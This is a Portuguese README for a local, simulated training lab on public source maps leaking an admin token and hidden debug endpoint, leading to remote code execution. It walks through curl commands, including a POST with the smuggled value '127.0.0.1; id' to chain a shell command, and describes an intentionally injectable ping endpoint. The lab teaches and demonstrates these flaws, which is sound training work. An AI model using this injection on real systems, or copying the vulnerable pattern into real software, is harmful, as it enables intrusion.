# Lab: Source Map Exposto em Produção → RCE

> ⚠️ Laboratório **didático e simulado**, para uso local/autorizado (treinamento,
> workshop, estudo próprio). Não exponha esses containers na internet. Não faça
> deploy desse código como está em nenhum ambiente real.

## O problema que este lab demonstra

É comum times de frontend rodarem build de produção com source maps habilitados
(`sourcemap: true` no bundler) e esquecerem de bloquear o acesso público aos arquivos
`.map` no servidor/CDN. Qualquer visitante pode baixar o `.map` e ler o array
`sourcesContent` — texto puro, sem minificação nem ofuscação — que pode conter código,
comentários e segredos que nunca aparecem no `bundle.js` real servido ao navegador.

Esse lab vai além: simula um bug real e documentado de **sourcemap "stale"/residual**
(comum em monorepos, caches de build e builds incrementais), em que um arquivo que
nunca fez parte do bundle compilado acaba listado no `sourcesContent` do `.map` — por
exemplo, código de uma ferramenta interna que ficou numa branch de feature e nunca foi
de fato importado/empacotado, mas cujo conteúdo sobrou no map por erro de pipeline de
build.

**Ponto central:** o `bundle.js` servido de verdade — mesmo prettificado/decodificado —
não contém absolutamente nenhuma pista do token ou do endpoint interno. A única forma
de descobrir essa informação é lendo o `.map`.

## Arquitetura

```
 browser → nginx:8080 (frontend, único serviço exposto ao host)
              ├─ serve dist/ (bundle.js + bundle.js.map)
              └─ proxy /api/* → backend:3000 (rede interna, não exposto ao host)
```

- `frontend/`: app estático (Vite, JS puro) com tela de login + dashboard dummy.
- `backend/`: API Express com rotas públicas (`/api/login`, `/api/data`) e uma rota
  interna oculta (`/api/_internal/debug/ping`), nunca referenciada pelo app real.
- O "vazamento" é produzido por `frontend/scripts/inject-fake-leak.mjs`, que roda depois
  do `vite build` e injeta uma entrada residual em `sources`/`sourcesContent` do `.map`
  gerado, apontando para `frontend/leaked-source/opsDebugClient.js` — um arquivo que
  **fica fora da pasta `src/`** e nunca é importado por nenhum módulo real do app.

## Como subir

```bash
make up        # ou: docker compose up --build -d
```

O app fica em `http://localhost:8080`.

## Exploração manual, passo a passo

1. Abra `http://localhost:8080` e veja o `<script src="/assets/index-XXXX.js">` no HTML:

   ```bash
   curl -s http://localhost:8080/ | grep -o '/assets/[^"]*\.js'
   ```

2. Baixe o bundle e procure o comentário `sourceMappingURL` no fim do arquivo:

   ```bash
   curl -s http://localhost:8080/assets/index-XXXX.js | grep -o 'sourceMappingURL=.*'
   ```

   Repare: **nada no bundle** (nem prettificado) menciona token, `_internal` ou `ping`.

3. Baixe o `.map` e leia o `sourcesContent` com `jq`:

   ```bash
   curl -s http://localhost:8080/assets/index-XXXX.js.map | jq '.sources, .sourcesContent'
   ```

   Vai aparecer uma entrada `../../src/internal/opsDebugClient.js` com o código
   completo do cliente interno, incluindo `ADMIN_DEBUG_TOKEN` e `OPS_DEBUG_ENDPOINT`.

4. Use o token vazado para chamar o endpoint interno — que tem um **command injection
   clássico**: o backend roda `ping -c 3 ${host}` sem sanitizar `host`, então
   encadeamos um segundo comando com `;`:

   ```bash
   curl -s -X POST http://localhost:8080/api/_internal/debug/ping \
     -H 'Content-Type: application/json' \
     -H 'X-Admin-Token: <token extraído do .map>' \
     -d '{"host": "127.0.0.1; id"}'
   ```

   A resposta traz a saída do `ping` seguida da saída de `id` — RCE confirmado dentro
   do container `backend`.

## Self-check automatizado

```bash
make exploit   # ou: node exploit/solve.mjs
```

Roda a cadeia completa (descobrir o `.map` → extrair token/endpoint → injection via
`ping`) e imprime o resultado de `id` executado dentro do container.

## Por que a RCE fica contida no container (sem `docker.sock`)

Esse lab **não** monta `/var/run/docker.sock` no backend. Fazer isso misturaria duas
classes de vulnerabilidade diferentes (sourcemap leak vs. docker escape) e exporia o
daemon Docker real de quem roda o lab — um risco real, não simulado. A lição aqui é
sobre exposição de `.map` levando a RCE; a RCE dentro do container `jsmaps-backend` já
cumpre esse objetivo de forma contida e segura.

## Remediação (no mundo real)

- Nunca sirva `.map` publicamente em produção: bloqueie no servidor/CDN
  (`location ~* \.map$ { deny all; }` no nginx, regra equivalente em outros proxies)
  ou gere sourcemaps "hidden" (sem o comentário `//# sourceMappingURL=` no bundle, e
  envie o `.map` só para a sua ferramenta de monitoramento de erros).
- Nunca hardcode tokens/segredos no código-fonte, nem em arquivos que "não vão para o
  bundle" — se o arquivo existe no repositório e passa por qualquer pipeline de build,
  ele pode acabar vazando por um caminho que você não previu (como neste lab).
- Nunca deixe endpoints de debug/administrativos sem autenticação forte e sem estarem
  atrás de uma rede restrita — autenticação por token fixo em header é tão fraca quanto
  não ter autenticação, se o token puder vazar.
- Nunca monte strings de usuário direto em comandos de shell. Use `execFile`/`spawn`
  com argumentos em array (nunca passando por `/bin/sh -c`), e valide `host` contra uma
  allowlist de formato (IP ou hostname) antes de qualquer execução.

## Nota sobre a técnica de injeção do .map

A entrada residual no `sourcesContent` é inserida manualmente por um script pós-build
(`frontend/scripts/inject-fake-leak.mjs`), em vez de depender de um comportamento
específico de alguma versão do Vite/Webpack em remover código morto do bundle mas
manter no map. Isso garante 100% de reprodutibilidade do lab, e imita fielmente a
classe de bug real: sourcemaps "stale"/residuais com `sourcesContent` de arquivos que
não fazem parte do bundle compilado — um problema documentado em builds de monorepo,
builds incrementais com cache, e pipelines de CI com artefatos de builds anteriores.
